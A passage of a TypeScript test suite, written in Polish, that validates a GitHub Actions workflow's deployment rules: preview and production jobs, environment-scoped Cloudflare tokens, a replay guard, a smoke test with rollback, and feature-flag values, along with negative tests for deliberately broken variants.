  if (p.environment !== 'preview') bledy.push('job Preview bez środowiska preview');
  const needs = Array.isArray(p.needs) ? p.needs : [p.needs];
  if (JSON.stringify(needs) !== JSON.stringify(['ci'])) bledy.push('job Preview nie czeka na ci');
  if (p.if !== IF_JOB_PREVIEW) bledy.push('wdrożenie dev nie wymaga target=preview');
  if ('continue-on-error' in p) bledy.push('job Preview z continue-on-error');
  const kp = p.steps ?? [];
  for (const k of kp) {
    if (k.if !== undefined) bledy.push(`job Preview: krok „${k.name}” ma warunek`);
    if ('continue-on-error' in k) bledy.push(`job Preview: krok „${k.name}” nieblokujący`);
  }
  const iDown = kp.findIndex((k) => (k.uses ?? '').startsWith('actions/download-artifact'));
  const iWd = kp.findIndex(jestWdrozeniem);
  if (iDown < 0) bledy.push('job Preview nie pobiera dist');
  else if (kp[iDown].with?.name !== ARTEFAKT_PREVIEW || kp[iDown].with?.path !== 'dist')
    bledy.push('job Preview pobiera zły artefakt');
  if (iWd >= 0 && iDown > iWd) bledy.push('job Preview wdraża przed pobraniem dist');
  if (kp.filter(jestWdrozeniem).length !== 1) bledy.push('job Preview: liczba wdrożeń ≠ 1');
  if (JSON.stringify(p.permissions) !== JSON.stringify(UPRAWNIENIA_PREVIEW))
    bledy.push('job Preview: inne uprawnienia tokenu');
  bledy.push(...naruszeniaTokenu(kp, 'preview', SEKRET_PREVIEW, 'job Preview'));
  const dev = kp.find(jestWdrozeniem);
  if (dev) {
    if (dev.with?.command !== KOMENDA_DEV) bledy.push('wdrożenie dev: komenda inna niż dokładna');
    if (dev.with?.apiToken !== API_TOKEN(SEKRET_PREVIEW))
      bledy.push('wdrożenie dev: apiToken inny niż sekret środowiska preview');
  }
  return bledy;
}

/**
 * MIX-2726 (allowlista, fail-closed): test dymny Preview i automatyczne wycofanie. Job smoke-preview
 * po ci i deploy-preview, tylko na celu preview, ze środowiskiem preview i dokładnymi uprawnieniami.
 * Test dymny bez warunku i bez continue-on-error (czerwony = job czerwony). Każdy krok po teście
 * tylko po czerwonym wyniku (`failure() && …`). Jedno wgranie (wycofanie) wyłącznie na dev, po wyborze
 * wersji, po sprawdzeniu tokenu i strażniku Turnstile, z artefaktu wybranego biegu. Ostatni krok =
 * alarm po czerwonym teście, bez sekretów. Produkcji to nie dotyczy (naruszeniaProd bez zmian).
 */
function naruszeniaSmoke(w: Workflow): string[] {
  const bledy: string[] = [];
  const z = w.jobs[JOB_SMOKE];
  if (!z) return [`brak joba ${JOB_SMOKE}`];
  const e = 'job testu dymnego';
  if (z.environment !== 'preview') bledy.push(`${e} bez środowiska preview`);
  const needs = Array.isArray(z.needs) ? z.needs : [z.needs];
  if (JSON.stringify(needs) !== JSON.stringify(['ci', JOB_PREVIEW]))
    bledy.push(`${e} nie czeka na ci i ${JOB_PREVIEW}`);
  if (z.if !== IF_JOB_PREVIEW) bledy.push(`${e} nie wymaga target=preview`);
  if ('continue-on-error' in z) bledy.push(`${e} z continue-on-error`);
  if (JSON.stringify(z.permissions) !== JSON.stringify(UPRAWNIENIA_SMOKE))
    bledy.push(`${e}: inne uprawnienia tokenu`);
  const p = w.jobs[JOB_PREVIEW];
  if (p?.outputs?.url !== URL_WGRANIA) bledy.push(`${JOB_PREVIEW} nie wystawia adresu wgrania`);
  if (p && krokiPreview(w).find(jestWdrozeniem)?.id !== 'deploy')
    bledy.push(`${JOB_PREVIEW}: wdrożenie bez id deploy`);
  const kroki = z.steps ?? [];
  const podpisy = kroki.map(podpisKroku);
  if (JSON.stringify(podpisy) !== JSON.stringify(KROKI_SMOKE))
    bledy.push(`${e}: lista kroków inna niż allowlista (${podpisy.join(', ')})`);
  bledy.push(...naruszeniaTresciSmoke(w, z, e));
  for (const k of kroki)
    if ('continue-on-error' in k) bledy.push(`${e}: krok „${k.name}” nieblokujący`);
  const i = (pred: (k: Krok) => boolean) => kroki.findIndex(pred);
  const iSmoke = i((k) => k.id === 'smoke');
  if (iSmoke < 0) return [...bledy, `${e}: brak kroku smoke`];
  const smoke = kroki[iSmoke];
  if (smoke.run !== RUN_SMOKE) bledy.push(`${e}: krok smoke zmieniony`);
  if (smoke.if !== undefined) bledy.push(`${e}: krok smoke ma warunek`);
  if (smoke.env?.SMOKE_URL !== '${{ needs.deploy-preview.outputs.url }}')
    bledy.push(`${e}: smoke nie sprawdza adresu tego wgrania`);
  for (const k of kroki.slice(0, iSmoke))
    if (k.if !== undefined || jestWdrozeniem(k)) bledy.push(`${e}: krok „${k.name}” przed smoke`);
  for (const k of kroki.slice(iSmoke + 1))
    if (!(k.if ?? '').startsWith('failure() && '))
      bledy.push(`${e}: krok „${k.name}” nie tylko po czerwonym teście`);
  const iWybor = i((k) => k.id === 'wybor');
  if (iWybor < 0) bledy.push(`${e}: brak wyboru wersji`);
  else if (kroki[iWybor].run !== RUN_WYBOR || kroki[iWybor].if !== IF_PO_CZERWONYM)
    bledy.push(`${e}: wybór wersji zmieniony`);
  const wd = kroki.filter(jestWdrozeniem);
  if (wd.length !== 1) bledy.push(`${e}: liczba wdrożeń ≠ 1`);
  const iWd = kroki.findIndex(jestWdrozeniem);
  const d = kroki[iWd];
  if (d) {
    if (d.id !== 'wycofanie') bledy.push(`${e}: wycofanie bez id`);
    if (d.with?.command !== KOMENDA_WYCOFANIA)
      bledy.push(`${e}: komenda wycofania inna niż dokładna`);
    if (d.with?.apiToken !== API_TOKEN(SEKRET_PREVIEW))
      bledy.push(`${e}: apiToken inny niż sekret środowiska preview`);
    if (d.with?.workingDirectory !== 'wycofanie') bledy.push(`${e}: wycofanie z bieżącego drzewa`);
    if (d.if !== IF_WYCOFANIA)
      bledy.push(`${e}: wycofanie bez warunku success każdego kroku przygotowania`);
    if (iWybor < 0 || iWd < iWybor) bledy.push(`${e}: wycofanie przed wyborem wersji`);
  }
  const przed = (pred: (k: Krok) => boolean, opis: string) => {
    const j = i(pred);
    if (j < 0) bledy.push(`${e}: brak kroku ${opis}`);
    else {
      if (kroki[j].if !== IF_PO_WYBORZE) bledy.push(`${e}: krok ${opis} bez warunku wyboru`);
      if (iWd >= 0 && j > iWd) bledy.push(`${e}: krok ${opis} po wycofaniu`);
      if (iWybor >= 0 && j < iWybor) bledy.push(`${e}: krok ${opis} przed wyborem wersji`);
      const id = Object.keys(KROKI_PRZYGOTOWANIA).find((x) => KROKI_PRZYGOTOWANIA[x] === opis);
      if (kroki[j].id !== id) bledy.push(`${e}: krok ${opis} bez id ${id}`);
    }
  };
  // W3: sekrety Access wyłącznie w env kroków testu dymnego; żadnych sekretów na poziomie joba.
  const poziomJoba = { ...z, steps: undefined };
  if (/\bsecrets\b/i.test(tekst(poziomJoba))) bledy.push(`${e}: sekret na poziomie joba`);
  for (const k of kroki) {
    const s = nazwySekretow(tekst(k));
    if (SEKRETY_ACCESS.some((n) => s.includes(n)) && !KROKI_Z_ACCESS.includes(k.id ?? ''))
      bledy.push(`${e}: sekret Access w kroku „${k.name}”`);
  }
  przed(
    (k) =>
      (k.run ?? '').startsWith('echo "msg=CI rollback ') &&
      k.env?.WYBOR_SHA === '${{ steps.wybor.outputs.sha }}',
    'commit message wycofania',
  );
  przed(
    (k) =>
      k.run === RUN_TOKEN('preview', SEKRET_PREVIEW) &&
      JSON.stringify(k.env) === JSON.stringify({ CF_TOKEN: API_TOKEN(SEKRET_PREVIEW) }),
    'sprawdzenia tokenu',
  );
  przed(
    (k) =>
      k.run === 'bash scripts/ci-turnstile-deploy.sh preview dev' &&
      k.env?.DIST_DIR === 'wycofanie/dist',
    'strażnika Turnstile',
  );
  przed(
    (k) =>
      (k.uses ?? '').startsWith('actions/download-artifact') &&
      k.with?.name === ARTEFAKT_PREVIEW &&
      k.with?.path === 'wycofanie/dist' &&
      k.with?.['run-id'] === '${{ steps.wybor.outputs.run_id }}' &&
      // W4: bez github-token download-artifact ignoruje run-id i bierze dist BIEŻĄCEGO biegu.
      k.with?.['github-token'] === '${{ github.token }}',
    'pobrania dist wybranego biegu',
  );
  przed(
    (k) =>
      (k.uses ?? '').startsWith('actions/checkout') &&
      k.with?.ref === '${{ steps.wybor.outputs.sha }}' &&
      k.with?.path === 'wycofanie',
    'checkout wybranego SHA',
  );
  przed((k) => k.env?.ASYSTENT_RDZEN_DEPLOY_KEY !== undefined, 'instalacji zależności wersji');
  przed((k) => (k.run ?? '').startsWith('npm install --global '), 'wranglera poza drzewem');
  const po = kroki.find((k) => k.id === 'smoke_po');
  if (!po || po.run !== RUN_SMOKE_PO || po.if !== IF_PO_WYCOFANIU)
    bledy.push(`${e}: brak testu dymnego po wycofaniu`);
  else if (po.env?.SMOKE_URL !== '${{ steps.wycofanie.outputs.deployment-url }}')
    bledy.push(`${e}: test po wycofaniu nie sprawdza adresu wycofania`);
  const alarm = kroki[kroki.length - 1];
  if (!alarm || alarm.run !== RUN_ALARM || alarm.if !== IF_PO_CZERWONYM)
    bledy.push(`${e}: ostatni krok nie jest alarmem po czerwonym teście`);
  else if (/\bsecrets\b/.test(tekst(alarm))) bledy.push(`${e}: alarm z sekretem`);
  for (const k of krokiProd(w))
    if (/preview-(smoke|rollback)/.test(tekst(k))) bledy.push('job produkcji używa testu Preview');
  return bledy;
}

/**
 * Napisy z wyrażeniami (całe zadanie / reszta workflow) do przeszukania pod kątem `secrets`.
 * Ucieczki JSON znaków sterujących (nowa linia, tabulator…) zamienione na spację: inaczej litera
 * ucieczki styka się z `secrets` i `\bsecrets` nie trafia.
 */
const tekst = (x: unknown) => JSON.stringify(x ?? null).replace(/\\(?:[bfnrt]|u[0-9a-f]{4})/g, ' ');
/** Odwołania nazwane `secrets.NAZWA` (nazwa wielkimi literami, jak w GitHub). */
const nazwySekretow = (s: string) =>
  [...s.matchAll(/\bsecrets\s*\.\s*([A-Za-z_][A-Za-z0-9_]*)/gi)].map((m) => m[1].toUpperCase());
/** Każde wystąpienie słowa `secrets`, po którym NIE idzie `.NAZWA` (secrets[…], toJSON(secrets), secrets: inherit). */
const dostepDynamiczny = (s: string) =>
  [...s.matchAll(/\bsecrets\b(?!\s*\.\s*[A-Za-z_])/gi)].length > 0;

/**
 * MIX-1976 r2 (allowlista, fail-closed): tokeny Cloudflare wyłącznie jako sekrety środowisk.
 * (a) sekret repo `CLOUDFLARE_API_TOKEN` gdziekolwiek = naruszenie; (b)/(c) job Preview z sekretem
 * produkcji i odwrotnie; (d) sekret Cloudflare w jobie bez pasującego środowiska (także w ci);
 * (f) dynamiczny dostęp do `secrets`; poza tym każdy job ma allowlistę nazw sekretów.
 * Ochrona przed re-runem starych biegów i gałęziami ze zmienionym ci.yml NIE wynika z tego pliku:
 * daje ją brak sekretu repo (krok ręczny iv) i reguły gałęzi środowisk; tu sprawdzamy tylko, że
 * nowy ci.yml nie odwołuje się do sekretu repo (forma A-RERUN niżej).
 */
function naruszeniaSekretow(w: Workflow): string[] {
  const bledy: string[] = [];
  const { jobs, ...reszta } = w;
  const poza = tekst(reszta);
  if (nazwySekretow(poza).length > 0 || dostepDynamiczny(poza))
    bledy.push('workflow: sekret poza jobem');
  for (const [id, zad] of Object.entries(jobs ?? {})) {
    const s = tekst(zad);
    if (dostepDynamiczny(s)) bledy.push(`job „${id}”: dynamiczny dostęp do secrets`);
    const dozwolone = SEKRETY_JOBU[id] ?? [];
    for (const n of new Set(nazwySekretow(s))) {
      if (n === SEKRET_REPO)
        bledy.push(`job „${id}”: sekret repo ${SEKRET_REPO} (dozwolone tylko sekrety środowisk)`);
      if (id === JOB_PREVIEW && n === SEKRET_PROD)
        bledy.push(`job Preview używa sekretu produkcji ${SEKRET_PROD}`);
      if (id === JOB_PROD && n === SEKRET_PREVIEW)
        bledy.push(`job produkcji używa sekretu Preview ${SEKRET_PREVIEW}`);
      const env = SRODOWISKO_SEKRETU[n];
      if (env !== undefined && zad.environment !== env)
        bledy.push(`job „${id}” używa sekretu ${n} bez środowiska ${env}`);
      if (!dozwolone.includes(n)) bledy.push(`job „${id}”: sekret ${n} spoza listy`);
    }
  }
  return bledy;
}

/**
 * MIX-1976 (allowlista, fail-closed): produkcja wdraża się wyłącznie w jobie deploy-prod ze
 * środowiskiem `production` (wymagana akceptacja w GitHub), po jobie ci i tylko na celu prod.
 * Jedyne joby to ci, deploy-preview i deploy-prod; środowisko ma tylko deploy-prod (production)
 * i deploy-preview (preview), job ci (PR, main, dev) nie; żaden krok joba produkcji nie ma
 * własnego warunku ani continue-on-error.
 */
function naruszeniaProd(w: Workflow): string[] {
  const bledy: string[] = [];
  const nazwy = Object.keys(w.jobs ?? {}).sort();
  if (JSON.stringify(nazwy) !== JSON.stringify(['ci', JOB_PREVIEW, JOB_SMOKE, JOB_PROD].sort()))
    bledy.push(`joby inne niż ci, ${JOB_PREVIEW}, ${JOB_SMOKE} i ${JOB_PROD}: ${nazwy.join(',')}`);
  for (const [id, zad] of Object.entries(w.jobs ?? {}))
    if (id !== JOB_PROD && id !== JOB_PREVIEW && id !== JOB_SMOKE && zad.environment !== undefined)
      bledy.push(`job „${id}” ma środowisko (PR i main biegną w nim bez akceptacji)`);
  const ci = w.jobs.ci;
  if (ci.outputs?.target !== OUTPUT_TARGET) bledy.push('job ci nie wystawia celu (outputs.target)');
  if (ci.steps.some((k) => k.run === RUN_GUARD)) bledy.push('strażnik powtórek w jobie ci');
  if (ci.steps.some(jestWdrozeniem)) bledy.push('job ci wdraża (bez środowiska)');
  if (JSON.stringify(ci.permissions) !== JSON.stringify({ contents: 'read' }))
    bledy.push('job ci: inne uprawnienia tokenu niż contents: read');
  if (ci.steps.filter(jestUploadem).length !== 2) bledy.push('job ci: liczba przekazań dist ≠ 2');
  const up = artefaktProd(w);
  if (!up) bledy.push('brak przekazania dist do joba produkcji');
  else {
    if (up.if !== IF_PROD) bledy.push('przekazanie dist nie wymaga target=prod');
    if (up.with?.name !== ARTEFAKT || up.with?.path !== 'dist')
      bledy.push('przekazanie dist: zła nazwa albo ścieżka');
  }
  const p = w.jobs[JOB_PROD];
  if (!p) {
    bledy.push(`brak joba ${JOB_PROD}`);
    return bledy;
  }
  if (p.environment !== 'production') bledy.push('job produkcji bez środowiska production');
  const needs = Array.isArray(p.needs) ? p.needs : [p.needs];
  if (JSON.stringify(needs) !== JSON.stringify(['ci'])) bledy.push('job produkcji nie czeka na ci');
  if (p.if !== IF_JOB_PROD) bledy.push('job produkcji nie wymaga target=prod');
  if ('continue-on-error' in p) bledy.push('job produkcji z continue-on-error');
  const kp = p.steps ?? [];
  for (const k of kp) {
    if (k.if !== undefined) bledy.push(`job produkcji: krok „${k.name}” ma warunek`);
    if (k['continue-on-error']) bledy.push(`job produkcji: krok „${k.name}” nieblokujący`);
  }
  const iDown = kp.findIndex((k) => (k.uses ?? '').startsWith('actions/download-artifact'));
  const iMain = kp.findIndex(jestWdrozeniem);
  if (iDown < 0) bledy.push('job produkcji nie pobiera dist');
  else if (kp[iDown].with?.name !== ARTEFAKT || kp[iDown].with?.path !== 'dist')
    bledy.push('job produkcji pobiera zły artefakt');
  if (iMain >= 0 && iDown > iMain) bledy.push('job produkcji wdraża przed pobraniem dist');
  if (kp.filter(jestWdrozeniem).length !== 1) bledy.push('job produkcji: liczba wdrożeń ≠ 1');
  const iEnv = kp.findIndex((k) => k.run === RUN_ENV_GUARD);
  if (iEnv < 0) bledy.push('brak strażnika środowiska (ci-env-guard)');
  else if (iMain >= 0 && iEnv > iMain) bledy.push('strażnik środowiska po wdrożeniu main');
  if (JSON.stringify(p.permissions) !== JSON.stringify(UPRAWNIENIA_PROD))
    bledy.push('job produkcji: inne uprawnienia tokenu');
  bledy.push(...naruszeniaTokenu(kp, 'production', SEKRET_PROD, 'job produkcji'));
  const m = kp.find(jestWdrozeniem);
  if (m && m.with?.apiToken !== API_TOKEN(SEKRET_PROD))
    bledy.push('wdrożenie main: apiToken inny niż sekret środowiska production');
  return bledy;
}

/** Lista naruszeń reguł CI (pusta = poprawne). */
function naruszenia(w: Workflow): string[] {
  const bledy: string[] = [];
  const kroki = w.jobs.ci.steps;
  if (!w.on.push.branches.includes('dev')) bledy.push('push nie obejmuje dev');
  for (const b of ['main', 'master'])
    if (!w.on.push.branches.includes(b)) bledy.push(`push nie obejmuje ${b}`);
  if ((w.on.pull_request?.branches ?? []).includes('dev'))
    bledy.push('PR na dev uruchamia CI z wdrożeniem');
  // Żaden warunek nie może sam porównywać ref/zdarzenia: `==` w Actions ignoruje wielkość liter.
  for (const [id, zad] of Object.entries(w.jobs ?? {})) {
    if (/github\.(ref|event_name)/.test(String(zad.if ?? '')))
      bledy.push(
        `job „${id}”: warunek na github.ref/event_name (bez rozróżnienia wielkości liter)`,
      );
    for (const k of zad.steps ?? [])
      if (/github\.(ref|event_name)/.test(k.if ?? ''))
        bledy.push(
          `krok „${k.name}”: warunek na github.ref/event_name (bez rozróżnienia wielkości liter)`,
        );
  }
  const iTarget = kroki.findIndex((k) => k.id === 'target');
  if (iTarget < 0) bledy.push('brak kroku target');
  else {
    if (kroki[iTarget].run !== RUN_TARGET) bledy.push('krok target nie woła skryptu strażnika');
    if (kroki[iTarget].if) bledy.push('krok target ma warunek');
  }
  // Wdrożenia main i dev; jedyne dodatkowe (wycofanie Preview, MIX-2726) sprawdza naruszeniaSmoke.
  const wd = wdrozeniaBezWycofania(w);
  if (wd.length !== 2) bledy.push(`oczekiwano 2 wdrożeń, jest ${wd.length}`);
  bledy.push(...naruszeniaSmoke(w));
  const main = wdrozenieMain(w);
  const dev = wdrozenieDev(w);
  if (!main) bledy.push('brak wdrożenia main');
  else {
    if (!krokiProd(w).includes(main)) bledy.push(`wdrożenie main poza jobem ${JOB_PROD}`);
    if (main.if !== undefined) bledy.push('wdrożenie main ma własny warunek (cel ustala job)');
    if (main.with?.command.includes('--branch=dev'))
      bledy.push('wdrożenie main używa --branch=dev');
  }
  if (dev && !krokiPreview(w).includes(dev)) bledy.push(`wdrożenie dev poza jobem ${JOB_PREVIEW}`);
  bledy.push(...naruszeniaProd(w));
  bledy.push(...naruszeniaPreview(w));
  bledy.push(...naruszeniaSekretow(w));
  if (!dev) bledy.push('brak wdrożenia dev');
  else {
    if (dev.if !== undefined) bledy.push('wdrożenie dev ma własny warunek (cel ustala job)');
    if (dev.with?.command.includes('--branch=main'))
      bledy.push('wdrożenie na dev nie używa --branch=dev');
  }
  for (const k of wd) {
    if (
      !(k.with?.command ?? '').startsWith(
        'pages deploy dist --project-name=mixturemarketing-stona ',
      )
    )
      bledy.push(`wdrożenie „${k.name}”: zła komenda`);
    if (kroki.includes(k) && kroki.indexOf(k) < iTarget)
      bledy.push(`wdrożenie „${k.name}” przed krokiem target`);
  }
  // Strażnik powtórek: w jobie produkcji przed wdrożeniem, bez warunku i bez continue-on-error.
  const kp = krokiProd(w);
  const strazPos = kp.findIndex((k) => k.run === RUN_GUARD);
  if (strazPos < 0) bledy.push('brak strażnika powtórek (main-tip)');
  else {
    const s = kp[strazPos];
    if (s.if !== undefined) bledy.push('strażnik powtórek ma warunek');
    if (s['continue-on-error']) bledy.push('strażnik powtórek nie blokuje (continue-on-error)');
    if (main && kp.includes(main) && strazPos > kp.indexOf(main))
      bledy.push('strażnik powtórek po wdrożeniu main');
  }
  // Kroki jakości (bez `if`, więc idą też na dev) poprzedzają oba przekazania dist do wdrożeń.
  const jakosc = [
    ['npm run lint', 'lint'],
    ['npx tsc --noEmit -p tsconfig.json', 'tsc'],
    ['npx tsc --noEmit -p functions/tsconfig.json', 'tsc functions'],
    ['npm run test -- --run', 'testy'],
    ['npm run build', 'build'],
  ];
  for (const [run, nazwa] of jakosc) {
    const i = kroki.findIndex((k) => k.run === run);
    if (i < 0) bledy.push(`brak kroku ${nazwa}`);
    else {
      if (kroki[i].if) bledy.push(`krok ${nazwa} ma warunek (nie pójdzie na dev)`);
      for (const d of [artefaktPreview(w), artefaktProd(w)])
        if (d && kroki.includes(d) && kroki.indexOf(d) < i)
          bledy.push(`wdrożenie przed krokiem ${nazwa}`);
    }
  }
  // Przełączniki: każdy z kodu jest w buildzie; w Preview '1', na produkcji i w PR puste (poza MIX-1465).
  const zmienne = krokBuild(w)?.env ?? {};
  for (const f of przelacznikiZKodu()) {
    const wyr = zmienne[f];
    if (wyr === undefined) {
      bledy.push(`build bez ${f}`);
      continue;
    }
    let preview = '';
    let prod = '';
    let poza = '';
    try {
      preview = wartoscFlagi(wyr, 'preview');
      prod = wartoscFlagi(wyr, 'prod');
      poza = wartoscFlagi(wyr, 'none');
    } catch (e) {
      bledy.push(`${f}: ${(e as Error).message}`);
      continue;
    }
    const naProd = WLACZONE_NA_PROD.has(f) || WLACZONE_NA_PROD_BEZ_PR.has(f) ? '1' : '';
    const naPoza = WLACZONE_NA_PROD.has(f) ? '1' : '';
    if (preview !== '1') bledy.push(`${f} nie jest włączony w Preview`);
    if (prod !== naProd) bledy.push(`${f}: zła wartość na produkcji (${JSON.stringify(prod)})`);
    if (poza !== naPoza) bledy.push(`${f}: zła wartość poza wdrożeniem (${JSON.stringify(poza)})`);
  }
  bledy.push(...naruszeniaZasiegu(w));
  return bledy;
}

const kopia = (): Workflow => structuredClone(wczytaj());
const krokiCi = (w: Workflow) => w.jobs.ci.steps;
const wstawPoBuildzie = (w: Workflow, k: Krok) =>
  krokiCi(w).splice(krokiCi(w).indexOf(krokBuild(w)) + 1, 0, k);
const wstawPrzedBuildem = (w: Workflow, k: Krok) =>
  krokiCi(w).splice(krokiCi(w).indexOf(krokBuild(w)), 0, k);

describe('ci.yml: wdrożenie Preview z gałęzi dev i produkcji z main', () => {
  it('prawdziwy plik spełnia wszystkie reguły', () => {
    expect(naruszenia(wczytaj())).toEqual([]);
  });

  it('push obejmuje main, master i dev; pull_request nie obejmuje dev', () => {
    const w = wczytaj();
    expect(w.on.push.branches).toEqual(['main', 'master', 'dev']);
    expect(w.on.pull_request?.branches).toEqual(['main', 'master']);
  });

  it('cel wyznacza skrypt (krok target), a nie wyrażenie github.ref', () => {
    const k = wczytaj().jobs.ci.steps.find((x) => x.id === 'target');
    expect(k?.run).toBe(RUN_TARGET);
    expect(k?.if).toBeUndefined();
  });

  it('wdrożenie dev: job deploy-preview (target=preview), dokładna komenda, token środowiska preview', () => {
    const w = wczytaj();
    const dev = wdrozenieDev(w);
    expect(w.jobs[JOB_PREVIEW].if).toBe(IF_JOB_PREVIEW);
    expect(krokiPreview(w)).toContain(dev);
    expect(dev?.if).toBeUndefined();
    expect(dev?.with?.command).toBe(KOMENDA_DEV);
    expect(dev?.with?.apiToken).toBe('${{ secrets.CLOUDFLARE_API_TOKEN_PREVIEW }}');
  });

  it('wdrożenie main: job deploy-prod (target=prod), dokładna komenda, strażnik powtórek przed nim', () => {
    const w = wczytaj();
    const main = wdrozenieMain(w)!;
    expect(w.jobs[JOB_PROD].if).toBe(IF_JOB_PROD);
    expect(main.if).toBeUndefined();
    expect(main.with?.command).toBe(KOMENDA_MAIN);
    expect(main.with?.wranglerVersion).toBe('4');
    const kroki = krokiProd(w);
    const straz = kroki.find((k) => k.run === RUN_GUARD)!;
    expect(straz.if).toBeUndefined();
    expect(kroki.indexOf(straz)).toBeLessThan(kroki.indexOf(main));
  });

  it('kroki sanityzacji: main tylko w jobie produkcji, dev tylko w jobie Preview', () => {
    const w = wczytaj();
    const kroki = w.jobs.ci.steps;
    expect(kroki.find((x) => x.id === 'commit')).toBeUndefined();
    expect(kroki.find((x) => x.id === 'commit_dev')).toBeUndefined();
    expect(krokiProd(w).find((x) => x.id === 'commit')?.run).toContain('(main)');
    const dev = krokiPreview(w).find((x) => x.id === 'commit_dev');
    expect(dev?.if).toBeUndefined();
    expect(dev?.run).toContain('(dev)');
  });

  it('żaden warunek nie porównuje github.ref ani github.event_name', () => {
    const w = wczytaj();
    expect(Object.keys(w.jobs).length).toBe(4);
    for (const z of Object.values(w.jobs)) {
      expect(String(z.if ?? '')).not.toMatch(/github\.(ref|event_name)/);
      for (const k of z.steps) expect(k.if ?? '').not.toMatch(/github\.(ref|event_name)/);
    }
  });
});

describe('ci.yml: przełączniki VITE_MM_* (MIX-1411: Preview włączone; produkcja = WLACZONE_NA_PROD)', () => {
  it('lista z kodu jest niepusta i zawiera znane przełączniki (kontrola grepa)', () => {
    const lista = przelacznikiZKodu();
    expect(lista.length).toBeGreaterThanOrEqual(5);
    for (const f of [
      'VITE_MM_MOBILE_MENU_B',
      'VITE_MM_TESTIMONIALS',
      'VITE_MM_VIEW_TRANSITIONS',
      'VITE_MM_LIVE_PRICE_BAR',
      'VITE_MM_COOKIE_BANNER_STATIC',
      'VITE_MM_PORTFOLIO_VIDEO', // MIX-1873
      'VITE_MM_CUSTOMAPP_PSYCHON', // MIX-1975
      'VITE_MM_PROCESS_TIMELINE', // MIX-1317
    ])
      expect(lista).toContain(f);
    for (const n of NIE_PRZELACZNIKI) expect(lista).not.toContain(n);
  });

  it('build Preview ustawia KAŻDY przełącznik z kodu na 1', () => {
    const zmienne = zmienneBuildu(wczytaj());
    for (const f of przelacznikiZKodu()) expect(wartoscFlagi(zmienne[f], 'preview')).toBe('1');
  });

  it('build produkcji i PR: puste poza WLACZONE_NA_PROD (MIX-1465, MIX-1833, MIX-1838); /cennik/ (MIX-2077) i PsychON (MIX-2054) na produkcji, w PR puste', () => {
    const zmienne = zmienneBuildu(wczytaj());
    for (const f of przelacznikiZKodu()) {
      const naProd = WLACZONE_NA_PROD.has(f) || WLACZONE_NA_PROD_BEZ_PR.has(f) ? '1' : '';
      const wPr = WLACZONE_NA_PROD.has(f) ? '1' : '';
      expect(wartoscFlagi(zmienne[f], 'prod')).toBe(naProd);
      expect(wartoscFlagi(zmienne[f], 'none')).toBe(wPr);
    }
  });
});

describe('ci.yml: warianty psute celowo są wykrywane (negatywne nogi)', () => {
  it('bez dev w push', () => {
    const w = kopia();
    w.on.push.branches = ['main', 'master'];
    expect(naruszenia(w)).toContain('push nie obejmuje dev');
  });
  it('(h) job Preview bez żadnego warunku', () => {
    const w = kopia();
    delete w.jobs[JOB_PREVIEW].if;
    expect(naruszenia(w)).toContain('wdrożenie dev nie wymaga target=preview');
  });
  it('job Preview z warunkiem na github.ref (bez rozróżnienia wielkości liter)', () => {
    const w = kopia();
    w.jobs[JOB_PREVIEW].if = "github.event_name == 'push' && github.ref == 'refs/heads/dev'";
    const b = naruszenia(w).join('|');
    expect(b).toMatch(/job „deploy-preview”: warunek na github\.ref\/event_name/);
    expect(b).toMatch(/wdrożenie dev nie wymaga target=preview/);
  });
  it('krok wdrożenia dev z warunkiem na github.ref', () => {
    const w = kopia();
    wdrozenieDev(w)!.if = "github.ref == 'refs/heads/dev'";
    const b = naruszenia(w).join('|');
    expect(b).toMatch(
      /krok „🚀 Deploy to Cloudflare Pages \(Preview dev\)”: warunek na github\.ref/,
    );
    expect(b).toMatch(/wdrożenie dev ma własny warunek/);
  });
  it('(h) job Preview na celu prod', () => {
    const w = kopia();
    w.jobs[JOB_PREVIEW].if = IF_JOB_PROD;
    expect(naruszenia(w)).toContain('wdrożenie dev nie wymaga target=preview');
  });
  it('wdrożenie dev pushuje na --branch=main (nadpisałoby produkcję)', () => {
    const w = kopia();
    const dev = wdrozenieDev(w)!;
    dev.with!.command = dev.with!.command.replace('--branch=dev', '--branch=main');
    expect(naruszenia(w).join('|')).toMatch(/wdrożenie na dev nie używa --branch=dev/);
  });
  it('job produkcji na celu preview (produkcja z Preview)', () => {
    const w = kopia();
    w.jobs[JOB_PROD].if = "needs.ci.outputs.target == 'preview'";
    expect(naruszenia(w)).toContain('job produkcji nie wymaga target=prod');
  });
  it('job produkcji z warunkiem alternatywnym', () => {
    const w = kopia();
    w.jobs[JOB_PROD].if = `${IF_JOB_PROD} || needs.ci.outputs.target == 'preview'`;
    expect(naruszenia(w)).toContain('job produkcji nie wymaga target=prod');
  });
  it('wdrożenie main z własnym warunkiem', () => {
    const w = kopia();
    wdrozenieMain(w)!.if = 'always()';
    expect(naruszenia(w)).toContain('wdrożenie main ma własny warunek (cel ustala job)');
  });
  it('brak kroku target', () => {
    const w = kopia();
    w.jobs.ci.steps = w.jobs.ci.steps.filter((k) => k.id !== 'target');
    expect(naruszenia(w)).toContain('brak kroku target');
  });
  it('krok target nie woła skryptu strażnika', () => {
    const w = kopia();
    w.jobs.ci.steps.find((k) => k.id === 'target')!.run = 'echo target=prod >> "$GITHUB_OUTPUT"';
    expect(naruszenia(w)).toContain('krok target nie woła skryptu strażnika');
  });
  it('brak strażnika powtórek', () => {
    const w = kopia();
    w.jobs[JOB_PROD].steps = krokiProd(w).filter((k) => k.run !== RUN_GUARD);
    expect(naruszenia(w)).toContain('brak strażnika powtórek (main-tip)');
  });
  it('strażnik powtórek przeniesiony do joba ci (przed akceptacją)', () => {
    const w = kopia();
    const kp = krokiProd(w);
    const [s] = kp.splice(
      kp.findIndex((k) => k.run === RUN_GUARD),
      1,
    );
    wstawPoBuildzie(w, s);
    const n = naruszenia(w);
    expect(n).toContain('brak strażnika powtórek (main-tip)');
    expect(n).toContain('strażnik powtórek w jobie ci');
  });
  it('strażnik powtórek po wdrożeniu main', () => {
    const w = kopia();
    const kroki = krokiProd(w);
    const [s] = kroki.splice(
      kroki.findIndex((k) => k.run === RUN_GUARD),
      1,
    );
    kroki.push(s);
    expect(naruszenia(w)).toContain('strażnik powtórek po wdrożeniu main');
  });
  it('strażnik powtórek nieblokujący (continue-on-error)', () => {
    const w = kopia();
    krokiProd(w).find((k) => k.run === RUN_GUARD)!['continue-on-error'] = true;
    expect(naruszenia(w)).toContain('strażnik powtórek nie blokuje (continue-on-error)');
  });
  it('strażnik powtórek z warunkiem (pomijany)', () => {
    const w = kopia();
    krokiProd(w).find((k) => k.run === RUN_GUARD)!.if = IF_PREVIEW;
    expect(naruszenia(w)).toContain('strażnik powtórek ma warunek');
  });
